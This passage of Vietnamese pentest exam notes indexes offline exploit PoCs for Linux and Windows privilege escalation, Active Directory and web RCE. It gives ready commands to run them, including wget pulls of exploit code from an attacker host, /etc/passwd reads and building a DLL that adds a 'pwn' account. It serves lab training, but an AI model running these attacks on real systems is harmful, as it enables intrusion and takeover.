| pedit COW (`PoC/linux-lpe-2026/pocs/CVE-2026-46331-pedit-cow/`) | Target Linux | Compile; Ubuntu dùng `--ubuntu` | `make; ./packet_edit_meme` |
| ptrace (`PoC/linux-lpe-2026/pocs/CVE-2026-46333-ptrace/`) | Target Linux | Compile; chạy user thường | `gcc -O2 -o pt CVE-2026-46333.c && ./pt` |
| CVE-2024-1086 (`PoC/CVE-2024-1086/`) | Target Linux | Compile `make` | `make && ./exploit` |
| CVE-2025-32463 (`PoC/CVE-2025-32463-sudo-chwoot/`) | Target Linux | Chạy script; cần gcc | `chmod +x sudo-chwoot.sh; ./sudo-chwoot.sh` |

**Lưu ý:** các PoC page-cache sửa `/usr/bin/su` trong RAM; **không reboot**. Nếu target không có Python, dùng bản C (CopyFail C, Fragnesia C).

### 4.2 Windows

| PoC | Chạy ở đâu | Sửa gì | Lệnh mẫu |
|---|---|---|---|
| RoguePlanet (`PoC/RoguePlanet/RoguePlanet.exe`) | Windows target | Không cần tham số | `RoguePlanet.exe` (chạy user thường, kiên nhẫn) |
| Dark Elevator (`PoC/CVE-2026-50343-InstallService-EoP/`) | Windows target | `-PayloadDll` đường dẫn DLL | `powershell -ep bypass -File .\exploit.ps1 -PayloadDll "C:\Users\Public\isp_exploit.dll"` |
| TrustedHive (`PoC/TrustedHive/bin/x64_TrustedHive_Boring_Console.exe`) | Windows target | `<input_file> <output_path>` | `.\x64_TrustedHive_Boring_Console.exe payload.exe C:\Windows\System32\poc.dll` |
| TrustedDpx (`PoC/CVE-2026-81963-TrustedDpx/bin/`) | Windows target | Sửa `TARGET_USER`/`FALLBACK_*` rồi build lại; đặt MSU cùng thư mục | xem mục 4.3 |
| BadSuccessor (`PoC/BadSuccessor-PoC/`) | Windows target (PowerShell) | `-TargetUser`, `-OU`, `-RubeusPath` | `Import-Module .\src\Invoke-BadSuccessor.ps1; Invoke-BadSuccessor -CheckOnly` |
| CVE-2025-29824 (`PoC/CVE-2025-29824/`) | Windows target | Build MSVC; chọn `win10_poc`/`win11_poc` | xem README repo |
| CVE-2025-62215 (`PoC/CVE-2025-62215_Windows_Kernel_PE/`) | Windows target | Build MSVC | xem README repo |

### 4.3 TrustedDpx build lại với user/pass của bạn

```bash
cd /home/kali/OnThi_2026/PoC/CVE-2026-81963-TrustedDpx
cp dpx_payload.c /tmp/dpx_payload.c
sed -i 's/FALLBACK_ACCOUNT/pwn/; s/CHANGE_ME_STRONG_PASSWORD/P@ssw0rd!/' /tmp/dpx_payload.c
x86_64-w64-mingw32-gcc -O2 -shared /tmp/dpx_payload.c -lnetapi32 -ladvapi32 -o bin/dpx.dll
# dpx_client.exe + dpx_watcher.exe đã build sẵn trong bin/
```

Chạy trên Windows (đặt file `.msu` cùng thư mục):

```cmd
dpx_watcher.exe C:\CVE-2026-81963 .\dpx.dll 180
dpx_client.exe C:\CVE-2026-81963\windows11.0-kb5122880-x64.msu C:\CVE-2026-81963
```

### 4.4 AD

| PoC | Chạy ở đâu | Sửa gì | Lệnh mẫu |
|---|---|---|---|
| Certighost (`PoC/CVE-2026-54121/certighost.py`) | Kali | `-d`, `-u`, `-p`, `--dc-ip`, `--ca-ip` (nếu cần) | `sudo python3 certighost.py -d $DOMAIN -u $USER -p '$PASS' --dc-ip $DC_IP` |
| LDAP Switcheroo (`PoC/CVE-2026-70229/CVE-2026-70229.py`) | Kali | `-t ldap://DC`, `-u`, `-p`, `-d`, `--delegate-to`, `--listen-ip` | `python3 CVE-2026-70229.py -t ldap://$DC_IP -u $USER -p '$PASS' -d $DOMAIN --rbcd --delegate-to 'CTRL01$' --listen-ip $KALI_IP` |
| NTLM Reflection (`PoC/CVE-2025-33073/CVE-2025-33073.py`) | Kali | `-u 'DOMAIN\user'`, `-p`, `-d KALI_IP`, `--dns-ip`, `--dc-fqdn`, `--target`, `--target-ip` | xem mục 4.5 |
| BadSuccessor | Windows target | `-TargetUser`, `-OU`, `-RubeusPath` | xem README `BadSuccessor-PoC` |

### 4.5 NTLM Reflection mẫu

```bash
python3 /home/kali/OnThi_2026/PoC/CVE-2025-33073/CVE-2025-33073.py \
  -u "$DOMAIN\\$USER" -p "$PASS" \
  -d $KALI_IP --dns-ip $DC_IP --dc-fqdn "dc.$DOMAIN" \
  --target "win.$DOMAIN" --target-ip $WIN_IP
```

### 4.6 Web / app PoCs

| PoC | Chạy ở đâu | Sửa gì | Lệnh mẫu |
|---|---|---|---|
| PHP2Shell (`PoC/php2shell-.../poc_109618.py`) | Kali | `-u` URL, `-c` lệnh (<=14 byte), `--fetch` | `python3 poc_109618.py -u http://$TARGET_IP/index.php -c 'id>px.php' --fetch /px.php` |
| NemesIIS (`PoC/CVE-2026-142748/poc.py`) | Kali | `--target` URL | `python3 poc.py --target http://$TARGET_IP` |
| GitLab (`PoC/CVE-2026-85706/exploit.py`) | Kali | target URL, `--read`, `--project` | `python3 exploit.py http://$TARGET_IP --read /etc/passwd` |
| React2Shell (`PoC/react2shell-poc/react2shell-poc.py`) | Kali | `-t` URL, `-c` lệnh, `--lhost/--lport` | `python3 react2shell-poc.py -t http://$TARGET_IP -c id` |
| Tomcat 2026-34486 (`PoC/cve_exps/tomcat-cve-2026-34486/`) | Kali | target host, port 4000, payload file | `python3 exp.py check $TARGET_IP 4000` |
| TeamCity 2026-63077 (`PoC/cve_exps/teamcity-cve-2026-63077/`) | Kali | URL, `--cmd`, `--webroot-relative` | `python3 exp.py exploit http://$TARGET_IP:8111 --cmd 'id' --webroot-relative ../webapps/ROOT` |
| WordPress 2026-14282 (`PoC/cve_exps/godam-wp-cve-2026-14282/`) | Kali | `-u` URL, `--cmd` | `python3 exp.py -u 'http://$TARGET_IP/?page_id=7' --cmd 'id'` |
| ColdFusion 2026-48282 (`PoC/cve_exps/coldfusion-cve-2026-48282/`) | Kali | `--url`, `--cmd` | `python3 exp.py --url http://$TARGET_IP:8500 --cmd 'id;whoami'` |
| FUXA 2026-25938 (`PoC/cve_exps/fuxa-cve-2026-25938/`) | Kali | target URL | `python3 exp.py check http://$TARGET_IP:1881` |
| Marimo 2026-39987 (`PoC/cve_exps/marimo-cve-2026-39987/`) | Kali | URL | `python3 exp.py exploit http://$TARGET_IP:2718 'id'` |
| MCPJam 2026-23744 (`PoC/cve_exps/mcpjam-cve-2026-23744/`) | Kali | URL, `--cmd` | `python3 exp.py http://$TARGET_IP:6274 exploit --cmd 'id'` |
| Roundcube 2025-49113 (`PoC/CVE-2025-49113/`) | Kali | URL, user, pass, cmd | `python3 CVE-2025-49113.py http://$TARGET_IP user@domain pass id` |
| Craft CMS 2025-32432 (`PoC/CVE-2025-32432/`) | Kali | URL, cmd | `python3 exploit.py -u http://$TARGET_IP -c 'id'` |
| PHP-CGI 2024-4577 (`PoC/CVE-2024-4577/`) | Kali | URL, PHP code | `python3 watchTowr-vs-php_cve-2024-4577.py -c "<?php system('id');?>" -t http://$TARGET_IP/test.php` |
| Jenkins 2024-23897 (`PoC/CVE-2024-23897/`) | Kali | URL, file | `python3 jenkins_fileread.py --url http://$TARGET_IP:8080 --file /etc/passwd` |
| TeamCity 2024-27198 (`PoC/RCity-CVE-2024-27198/`) | Kali | URL, cmd | `python3 RCity.py -t http://$TARGET_IP:8111 -c id` |
| CrushFTP 2024-4040 (`PoC/CrushFTP-CVE-2024-4040-illdeed/`) | Kali | URL, username | `python3 CVE-2024-4040.py http://$TARGET_IP:8080 --valid_username crushadmin` |
| SAP 2025-31324 (`PoC/CVE-2025-31324_PoC/`) | Kali | host/port/file/trigger | xem README repo |
| ServiceNow 2024-4879 (`PoC/CVE-2024-4879/`) | Kali | `nuclei -t servicenow.yaml` | `nuclei -t servicenow.yaml -l targets.txt` |

## 5. Prebuilt / offline binaries

| Thư mục | File | Ghi chú |
|---|---|---|
| `PoC/RoguePlanet/` | `RoguePlanet.exe` | Prebuilt |
| `PoC/CVE-2026-50343-InstallService-EoP/` | `exploit.ps1`, `isp_exploit.dll` | Chạy PowerShell |
| `PoC/TrustedHive/bin/` | `x64_TrustedHive_Boring_Console.exe` | Prebuilt |
| `PoC/CVE-2026-81963-TrustedDpx/bin/` | `dpx_client.exe`, `dpx_watcher.exe`, `dpx.dll` | Đã build bằng mingw |
| `PoC/CVE-2026-43503/` | source C | Compile trên target |
| `PoC/copy-fail-c/` | `exploit`, `exploit-passwd` | Static binary |
| `PoC/linux-lpe-2026/pocs/CVE-2026-46331-pedit-cow/` | `packet_edit_meme`, `test_cve` | Đã build |
| `PoC/linux-lpe-2026/pocs/CVE-2026-46333-ptrace/` | source C | Compile trên target |
| `PoC/v12-security-pocs/fragnesia/` | `fragnesia.c` | Compile trên target |
| `tools/windows/` | GodPotato, PrintSpoofer, Rubeus, SharpHound... | Prebuilt |
| `tools/web/ysoserial-all.jar` | Java | Dùng cho Tomcat/Java deserialization |

## 6. Compile trên target Linux (không Internet)

```bash
# Upload source
wget http://<KALI>:8000/PoC/dirtyfrag/exp.c -O /tmp/exp.c
gcc -O0 -Wall -o /tmp/exp /tmp/exp.c -lutil
chmod +x /tmp/exp
/tmp/exp
```

- Target có `gcc` theo đề.
- Nếu thiếu `-lutil`, bỏ `-lutil` (DirtyFrag cần `-lutil`).
- Với PoC static, upload binary đã build trên Kali nếu cùng kiến trúc x86_64.

## 7. Compile Windows PoC bằng mingw trên Kali

```bash
# DLL hijack
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c -lws2_32

# TrustedDpx
cd /home/kali/OnThi_2026/PoC/CVE-2026-81963-TrustedDpx
x86_64-w64-mingw32-gcc -O2 -municode dpx_client.c -lole32 -loleaut32 -ladvapi32 -luuid -o bin/dpx_client.exe
x86_64-w64-mingw32-gcc -O2 -municode dpx_watcher.c -o bin/dpx_watcher.exe
x86_64-w64-mingw32-gcc -O2 -shared dpx_payload.c -lnetapi32 -ladvapi32 -o bin/dpx.dll
```

- Kiểm tra kiến trúc: `file bin/*.exe` -> `PE32+ ... x86-64`.
- PoC C++ cần MSVC/Visual Studio hoặc mingw g++ (chưa cài) -> dùng prebuilt nếu có.

## 8. Kiểm tra PoC đã đúng chưa

1. `python3 -m py_compile script.py` (Python).
2. `gcc ...` không lỗi (C).
3. `file binary` đúng kiến trúc.
4. Chạy `--help` nếu có.
5. Chạy `check`/`probe` trước khi `exploit`.
6. Xác nhận bằng marker/shell/flag; không chỉ dựa vào response 200.
7. Lưu output vào `notes/`.

## 9. Lỗi thường gặp

| Lỗi | Xử lý |
|---|---|
| `ModuleNotFoundError` | Kiểm tra import; cài sẵn bằng pip trước kỳ thi; dùng Python venv nếu cần |
| `No such file or directory` | Sai đường dẫn; dùng đường dẫn tuyệt đối |
| `Connection refused` | Target chưa mở port, sai IP, firewall, tunnel chưa đúng |
| `Permission denied` | `chmod +x`; chạy đúng user; Windows cần quyền |
| `gcc: command not found` | Target không có gcc? Đề nói có; thử upload binary static |
| `Illegal instruction`/`Exec format error` | Sai kiến trúc; upload source và compile lại |
| `KRB_AP_ERR_SKEW` | Đồng bộ giờ (`ntpdate`/`faketime`) |
| `Timeout` khi exploit | Kiểm tra listener/LHOST; target có gọi về được không |
| PoC chạy nhưng không root | Kiểm tra version/kernel, đọc README, thử PoC khác |
| `nuclei` không có template | Dùng `/home/kali/nuclei-templates`; chạy `nuclei -u ... -t ...` |

## 10. Nhập lại range/domain (khi vào phòng thi)

```bash
cp /home/kali/OnThi_2026/vars.example.sh /home/kali/OnThi_2026/vars.sh
nano /home/kali/OnThi_2026/vars.sh
source /home/kali/OnThi_2026/vars.sh
```

Sau đó dùng biến:

```bash
nmap -Pn -n -p- --min-rate 3000 -T4 $TARGET_IP
nxc smb $DC_IP -u "$USER" -p "$PASS"
certipy-ad find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -vulnerable
python3 /home/kali/OnThi_2026/PoC/CVE-2026-54121/certighost.py -d $DOMAIN -u $USER -p "$PASS" --dc-ip $DC_IP
```

## 11. Quy trình chạy PoC chuẩn

1. Xác định PoC phù hợp (dấu hiệu/version).
2. Chọn chạy trên Kali hay target.
3. Sửa tham số (IP/URL/user/pass/LHOST/path).
4. Upload nếu cần; compile nếu cần.
5. Chạy `check`/`probe` trước.
6. Chạy `exploit`; mở listener trước nếu reverse shell.
7. Xác nhận `id`/`whoami`/marker/flag.
8. Lưu output + screenshot; ghi chú.


---
# FILE: 18_POC_2026_MO_RONG.md
---

# 18. POC 2026 MỞ RỘNG - KHO OFFLINE & DANH SÁCH CVE

> Tập trung 2026. Đã tải sẵn nhiều bộ PoC offline:
> - `PoC/cve_exps/` - 30+ PoC 2026 (Tomcat, GitLab, TeamCity, WordPress, ColdFusion, FUXA, Marimo, MCPJam, Rails, Metabase, Langflow, FreePBX...).
> - `PoC/linux-lpe-2026/` - CopyFail, DirtyFrag, Fragnesia, DirtyClone, pedit COW, ptrace.
> - `PoC/CVE-2026-PoCs/2026/` - 73 thư mục CVE 2026 (nhiều scanner/PoC cộng đồng; kiểm tra trước khi dùng).
> - `PoC/v12-security-pocs/fragnesia/` - Fragnesia C source.
> - `PoC/copy-fail-c/` - CopyFail C (static binary).
> - Các repo lẻ: PHP2Shell, NemesIIS, GitLab 85706, React2Shell, TeamCity, CrushFTP, SAP, ServiceNow, Certighost, BadSuccessor, LDAP Switcheroo, NTLM Reflection, RoguePlanet, TrustedHive, Dark Elevator, TrustedDpx...

## 1. Cách dùng nhanh các bộ offline

### 1.1 `PoC/cve_exps/` (khuyến nghị cho web 2026)

```bash
cd /home/kali/OnThi_2026/PoC/cve_exps/<dir>
python3 exp.py check http://<TARGET>
python3 exp.py exploit http://<TARGET> --cmd 'id; whoami'
# một số script có tham số riêng: xem README trong thư mục
```

Danh sách nổi bật:

| CVE | Thư mục | Cách chạy nhanh |
|---|---|---|
| CVE-2026-34486 Tomcat Tribes | `tomcat-cve-2026-34486/` | `python3 exp.py check <host> 4000`; cần payload CC6 (xem README) |
| CVE-2026-63077 TeamCity agent polling | `teamcity-cve-2026-63077/` | `python3 exp.py exploit http://<IP>:8111 --cmd 'id' --webroot-relative ../webapps/ROOT` |
| CVE-2026-14282 GoDAM WP upload | `godam-wp-cve-2026-14282/` | `python3 exp.py -u 'http://<IP>/?page_id=7' --cmd 'id'` |
| CVE-2026-16098 ProSolution WP | `prosolution-wp-cve-2026-16098/` | `python3 exp.py check --url http://<IP>:3401`; `exploit --url ... --nonce ... --cmd 'id'` |
| CVE-2026-15748 Forminator WP | `forminator-wp-cve-2026-15748/` | `python3 exp.py https://<IP>/page --mode exploit --cmd 'id'` |
| CVE-2026-63030/60137 WP2Shell | `wp2shell-cve-2026-63030-60137/` | xem README (public tools) |
| CVE-2026-64638 WordPress XSS2Shell | `wordpress-cve-2026-64638/` | `python3 exp.py check http://<IP>:8080`; `exploit --target ...`; `shell ... --app-password ...` |
| CVE-2026-48282 ColdFusion RDS | `coldfusion-cve-2026-48282/` | `python3 exp.py --url http://<IP>:8500 --cmd 'id;whoami'` |
| CVE-2026-25938 FUXA | `fuxa-cve-2026-25938/` | `python3 exp.py check http://<IP>:1881`; `exploit ... --cmd 'id'` |
| CVE-2026-39987 Marimo | `marimo-cve-2026-39987/` | `python3 exp.py exploit http://<IP>:2718 'id'` |
| CVE-2026-23744 MCPJam | `mcpjam-cve-2026-23744/` | `python3 exp.py http://<IP>:6274 exploit --cmd 'id'` |
| CVE-2026-66066 Rails Active Storage | `rails-cve-2026-66066/` | `python3 kr2s.py check http://<IP>:3000`; `read ... /etc/passwd` |
| CVE-2026-72898 Metabase SQLi | `metabase-cve-2026-72898/` | `python3 exp.py check http://<IP>:3001`; `exploit ...` |
| CVE-2026-9198 Langflow | `langflow-cve-2026-9198/` | `python3 exp.py exploit http://<IP>:7860` |
| CVE-2026-42271/48710 LiteLLM | `litellm-cve-2026-42271/` | xem README |
| CVE-2026-73665 FreePBX UCP | `freepbx-ucp-cve-2026-73665/` | `node l1_runner.js` (xem README) |
| CVE-2026-52608 Reportico | `reportico-cve-2026-52608/` | xem README |
| CVE-2026-19478 GitLab GraphQL | `gitlab-cve-2026-19478/` | `python3 check.py https://<IP>` (safe probe) |
| GeoServer 0day | `geoserver-jsonarraycontains-0day/` | xem README |
| CVE-2026-67195 Perspective | `perspective-cve-2026-67195/` | xem README |
| CVE-2026-69098 kotaemon | `kotaemon-cve-2026-69098/` | xem README |
| CVE-2026-69263 Flowise | `flowise-cve-2026-69263/` | xem README |
| CVE-2026-72776 AgenticSeek | `agenticseek-cve-2026-72776/` | xem README |
| CVE-2026-73034 DB-GPT | `dbgpt-cve-2026-73034/` | xem README |
| CVE-2026-73222 Claude Code Studio | `claude-code-studio-cve-2026-73222/` | xem README |
| CVE-2026-73519 WolfStack | `wolfstack-cve-2026-73519/` | xem README |
| CVE-2026-73678 MindsDB | `mindsdb-cve-2026-73678/` | xem README |
| CVE-2026-73843 OpenChoreo | `openchoreo-cve-2026-73843/` | `node exec_client.js` |
| CVE-2026-46339 9router | `9router-cve-2026-46339/` | xem README |
| CVE-2026-49819 UpSnap | `upsnap-cve-2026-49819/` | xem README |
| CVE-2026-9586 Switchvox | `switchvox-cve-2026-9586/` | xem README |
| CVE-2026-8452 Citrix NetScaler | `citrix-netscaler-cve-2026-8452/` | xem README (record) |
| CVE-2026-8037 Kemp LoadMaster | `kemp-cve-2026-8037/` | xem README |
| CVE-2026-20349 Cisco ASA/FTD | `cisco-cve-2026-20349/` | xem README (mock) |
| CVE-2026-71398 Adobe Campaign | `adobe-cve-2026-71398/` | xem README (framework) |
| CVE-2024-45519 Zimbra | `zimbra-postjournal-cve-2024-45519/` | xem README |

### 1.2 `PoC/linux-lpe-2026/` (Linux 2026)

| CVE | Thư mục | Lệnh |
|---|---|---|
| CVE-2026-31431 CopyFail | `pocs/CVE-2026-31431-copy-fail/` | `python3 copy_fail_exp.py` |
| CVE-2026-43284/43500 DirtyFrag | `pocs/CVE-2026-43284-43500-dirty-frag/` | `gcc -O0 -Wall -o exp exp.c -lutil && ./exp` |
| CVE-2026-46300 Fragnesia | `pocs/CVE-2026-46300-fragnesia/` | `python3 CVE-2026-46300.py` hoặc C |
| CVE-2026-43503 DirtyClone | `pocs/CVE-2026-43503-dirty-clone/` | `gcc -O2 -o dc CVE-2026-43503.c && ./dc` |
| CVE-2026-46331 pedit COW | `pocs/CVE-2026-46331-pedit-cow/` | `make; ./packet_edit_meme` (Ubuntu: `--ubuntu`) |
| CVE-2026-46333 ptrace | `pocs/CVE-2026-46333-ptrace/` | `gcc -O2 -o pt CVE-2026-46333.c && ./pt` |
| CVE-2026-64600 RefluXFS | (không có public exploit) | cần patch/reboot; không dùng PoC |
| CVE-2026-53264 net/sched | (public writeup) | tìm repo STAR Labs |
| CVE-2026-46215 DRM GEM | (public) | tìm PoC |
| CVE-2026-23111 nftables UAF | (public) | tìm PoC |
| CVE-2026-43456 bonding | (public) | tìm PoC |
| OVSwrap CVE-2026-64531 | (public) | tìm PoC |
| PinTheft / Januscape / Bad Epoll | (public) | tìm PoC |

### 1.3 `PoC/CVE-2026-PoCs/2026/` (73 CVE)

```bash
ls /home/kali/OnThi_2026/PoC/CVE-2026-PoCs/2026 | grep -i -E 'tomcat|gitlab|teamcity|wordpress|coldfusion|exchange|sharepoint|vcenter|forti|cisco|nginx|java|php|iis'
ls /home/kali/OnThi_2026/PoC/CVE-2026-PoCs/2026/CVE-2026-34486
```

Nhiều thư mục chỉ chứa scanner/PoC cộng đồng; đọc `README.md` trong từng thư mục trước khi chạy. Một số CVE nổi bật có trong bộ này:
- CVE-2026-34486 Tomcat Tribes
- CVE-2026-33824 Windows IKEEXT
- CVE-2026-46300 Fragnesia
- CVE-2026-31431 CopyFail
- CVE-2026-35616 FortiClient EMS
- CVE-2026-21643 FortiClient EMS SQLi
- CVE-2026-3854 GitHub Enterprise Server RCE
- CVE-2026-26980 Ghost CMS
- CVE-2026-27470 ZoneMinder SQLi
- CVE-2026-45659 SharePoint deserialization
- CVE-2026-0257 PAN-OS GlobalProtect
- CVE-2026-20182 Cisco SD-WAN auth bypass
- CVE-2026-0300 PAN-OS
- CVE-2026-21509 Office
- CVE-2026-24061 telnetd
- CVE-2026-25253 One-click RCE
- CVE-2026-27825 path traversal
- CVE-2026-42208 LiteLLM SQLi
- CVE-2026-41651 PackageKit
- CVE-2026-3888 snap-confine + systemd-tmpfiles
- CVE-2026-45585 YellowKey WinRE
- CVE-2026-42945 NGINX
- CVE-2026-0770 Langflow
- CVE-2026-1512 WordPress
- CVE-2026-22200 osTicket
- CVE-2026-22557 SQLi
- CVE-2026-22812 AI Agent
- CVE-2026-23980 Apache Superset
- CVE-2026-24688 pypdf
- CVE-2026-25769
- CVE-2026-26118 MCP
- CVE-2026-27172 camel-consul
- CVE-2026-29909 MRCMS
- CVE-2026-29923 LPE
- CVE-2026-32013 OpenClaw
- CVE-2026-33032 MCPwn
- CVE-2026-3891
- CVE-2026-40175
- CVE-2026-41091 Defender
- CVE-2026-44578
- CVE-2026-45185
- CVE-2026-48172
- CVE-2026-48710 BadHost
- CVE-2026-5027
- CVE-2026-5118 Divi Form Builder
- CVE-2026-9082 PostgreSQL
- CVE-2026-10520
- CVE-2026-1405
- CVE-2026-1492
- CVE-2026-1731
- CVE-2026-1999
- CVE-2026-20045
- CVE-2026-20131
- CVE-2026-20643
- CVE-2026-20687
- CVE-2026-21858
- CVE-2026-21962
- CVE-2026-22241
- CVE-2026-22738
- CVE-2026-23398
- CVE-2026-27579
- CVE-2026-27607
- CVE-2026-3055
- CVE-2026-31802
- CVE-2026-32809
- CVE-2026-30655
- CVE-2026-0265
- CVE-2026-0897

## 2. Bảng CVE 2026 trọng tâm (theo nhóm)

### 2.1 Web / ứng dụng (ưu tiên cao trong đề)

| CVE | Sản phẩm | Loại | PoC offline / lệnh | Ghi chú |
|---|---|---|---|---|
| CVE-2026-109618/109619 | PHP 5.4-8.5.11 | Unauth RCE | `PoC/php2shell-.../poc_109618.py` | Rất dễ gặp; app PHP bất kỳ |
| CVE-2026-142748 | IIS + ASP.NET | Unauth RCE | `PoC/CVE-2026-142748/poc.py` | NemesIIS |
| CVE-2026-85706 | GitLab 18.7-19.3.1 | Unauth file read | `PoC/CVE-2026-85706/exploit.py` | Cần public project |
| CVE-2026-19478 | GitLab GraphQL | Unauth code injection | `PoC/cve_exps/gitlab-cve-2026-19478/check.py` | Probe an toàn |
| CVE-2026-34486 | Tomcat Tribes | RCE | `PoC/cve_exps/tomcat-cve-2026-34486/` | Port 4000; cần CC6 payload |
| CVE-2026-63077 | TeamCity agent polling | RCE | `PoC/cve_exps/teamcity-cve-2026-63077/` | Deserialization |
| CVE-2026-14282 | GoDAM WP plugin | Upload RCE | `PoC/cve_exps/godam-wp-cve-2026-14282/` | WordPress plugin |
| CVE-2026-16098 | ProSolution WP | Unauth upload RCE | `PoC/cve_exps/prosolution-wp-cve-2026-16098/` | WordPress plugin |
| CVE-2026-15748 | Forminator WP | Unauth upload RCE | `PoC/cve_exps/forminator-wp-cve-2026-15748/` | WordPress plugin |
| CVE-2026-63030/60137 | WordPress 6.9.0-6.9.4 | Pre-auth RCE chain | `PoC/cve_exps/wp2shell-...` | Record/public tools |
| CVE-2026-64638 | WordPress | XSS -> RCE | `PoC/cve_exps/wordpress-cve-2026-64638/` | Cần admin app password |
| CVE-2026-48282 | Adobe ColdFusion | Unauth read/write -> RCE | `PoC/cve_exps/coldfusion-cve-2026-48282/` | RDS |
| CVE-2026-157914 | Lucee | RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-157914` | Kiểm tra |
| CVE-2026-25938 | FUXA | Unauth root RCE | `PoC/cve_exps/fuxa-cve-2026-25938/` | `/nodered/flows` |
| CVE-2026-39987 | Marimo | Unauth RCE | `PoC/cve_exps/marimo-cve-2026-39987/` | `/terminal/ws` |
| CVE-2026-23744 | MCPJam Inspector | Unauth command injection | `PoC/cve_exps/mcpjam-cve-2026-23744/` | `/api/mcp/connect` |
| CVE-2026-66066 | Rails Active Storage | File read -> RCE | `PoC/cve_exps/rails-cve-2026-66066/` | libvips |
| CVE-2026-72898 | Metabase | SQLi -> RCE | `PoC/cve_exps/metabase-cve-2026-72898/` | Pre-auth SQLi |
| CVE-2026-9198 | Langflow | Unauth RCE | `PoC/cve_exps/langflow-cve-2026-9198/` | |
| CVE-2026-42271/48710 | LiteLLM | Unauth RCE | `PoC/cve_exps/litellm-cve-2026-42271/` | CVSS 10/KEV |
| CVE-2026-73665 | FreePBX UCP | Unauth RCE | `PoC/cve_exps/freepbx-ucp-cve-2026-73665/` | Socket.IO + AMI |
| CVE-2026-52608 | Reportico | Unauth PHP code injection | `PoC/cve_exps/reportico-cve-2026-52608/` | |
| CVE-2026-67195 | Perspective | Unauth eval RCE | `PoC/cve_exps/perspective-cve-2026-67195/` | |
| CVE-2026-69098 | kotaemon | Unauth deserialization RCE | `PoC/cve_exps/kotaemon-cve-2026-69098/` | |
| CVE-2026-69263 | Flowise | Unauth RCE | `PoC/cve_exps/flowise-cve-2026-69263/` | |
| CVE-2026-72776 | AgenticSeek | Unauth RCE | `PoC/cve_exps/agenticseek-cve-2026-72776/` | |
| CVE-2026-73034 | DB-GPT | Path traversal -> file write | `PoC/cve_exps/dbgpt-cve-2026-73034/` | |
| CVE-2026-73222 | Claude Code Studio | Command injection | `PoC/cve_exps/claude-code-studio-cve-2026-73222/` | |
| CVE-2026-73519 | WolfStack | Hardcoded secret -> RCE | `PoC/cve_exps/wolfstack-cve-2026-73519/` | |
| CVE-2026-73678 | MindsDB | BYOK -> RCE | `PoC/cve_exps/mindsdb-cve-2026-73678/` | |
| CVE-2026-73843 | OpenChoreo | Unauth proxy/exec | `PoC/cve_exps/openchoreo-cve-2026-73843/` | Node script |
| CVE-2026-46339 | 9router | Unauth RCE | `PoC/cve_exps/9router-cve-2026-46339/` | |
| CVE-2026-49819 | UpSnap | Unauth superuser -> RCE | `PoC/cve_exps/upsnap-cve-2026-49819/` | |
| CVE-2026-9586 | Switchvox | SQLi -> RCE | `PoC/cve_exps/switchvox-cve-2026-9586/` | |
| CVE-2026-93603 | vm2 < 3.12.1 | Sandbox escape RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-93603` | Kiểm tra |
| CVE-2026-138442 | ServiceNow AI Platform | Sandbox escape | (theo dõi) | |
| CVE-2026-145693 | Exchange Server SE | XSS zero-day | `PoC/CVE-2026-PoCs/2026/CVE-2026-145693` | Chưa có patch |
| CVE-2026-55192 | Exchange | SSRF/deserialization/RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-55192` | Kiểm tra |
| CVE-2026-52194 | SharePoint | Deserialization/RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-52194` | Kiểm tra |
| CVE-2026-105519 | Microsoft IIS | RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-105519` | OOB Dec 2026 |
| CVE-2026-42945 | NGINX | RCE (public PoC) | `PoC/CVE-2026-PoCs/2026/CVE-2026-42945` | |
| CVE-2026-114938 | Java4Shell | RCE | (theo dõi) | |
| CVE-2026-142383 | FortiWeb | Path traversal | `PoC/CVE-2026-PoCs/2026/CVE-2026-142383` | |
| CVE-2026-147577 | FortiManager/FortiAnalyzer | Auth bypass RCE | (chưa có PoC) | KEV |
| CVE-2026-123890/123903/123910/123911 | VMware vCenter/ESXi | Auth bypass/RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-123903` | Kiểm tra |
| CVE-2026-59309 | VMware vCenter | Auth bypass | `PoC/CVE-2026-PoCs/2026/CVE-2026-59309` | |
| CVE-2026-0300 | PAN-OS Captive Portal | Buffer overflow | `PoC/CVE-2026-PoCs/2026/CVE-2026-0300` | |
| CVE-2026-0257 | PAN-OS GlobalProtect | Auth bypass/RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-0257` | |
| CVE-2026-131530 | Cisco Secure Email | Root RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-131530` | |
| CVE-2026-131524 | Cisco ASA/FTD | Unauth root RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-131524` | |
| CVE-2026-20182 | Cisco SD-WAN | Auth bypass | `PoC/CVE-2026-PoCs/2026/CVE-2026-20182` | |
| CVE-2026-20349 | Cisco ASA/FTD | SSL VPN DoS | `PoC/cve_exps/cisco-cve-2026-20349/` | Mock |
| CVE-2026-35616 | FortiClient EMS | Unauth RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-35616` | |
| CVE-2026-21643 | FortiClient EMS | SQLi | `PoC/CVE-2026-PoCs/2026/CVE-2026-21643` | |
| CVE-2026-52841 | FortiOS | Auth bypass/RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-52841` | |
| CVE-2026-21344 | FortiGate SSL-VPN | Heap overflow | `PoC/CVE-2026-PoCs/2026/CVE-2026-21344` | |
| CVE-2026-21588 | VMware ESXi OpenSLP | UAF | `PoC/CVE-2026-PoCs/2026/CVE-2026-21588` | |
| CVE-2026-63587 | VMware ESXi | Sandbox escape | `PoC/CVE-2026-PoCs/2026/CVE-2026-63587` | |
| CVE-2026-8452 | Citrix NetScaler | SAML heap overflow | `PoC/cve_exps/citrix-netscaler-cve-2026-8452/` | Record |
| CVE-2026-8037 | Kemp LoadMaster | Pre-auth RCE | `PoC/cve_exps/kemp-cve-2026-8037/` | Mock |

### 2.2 Linux kernel LPE 2026

| CVE / tên | Ảnh hưởng | PoC offline | Ghi chú |
|---|---|---|---|
| CVE-2026-31431 CopyFail | kernel 2017 -> 2026-04 | `PoC/copy-fail-CVE-2026-31431/`, `PoC/copy-fail-c/`, `PoC/linux-lpe-2026/...` | Rất ổn định, ưu tiên |
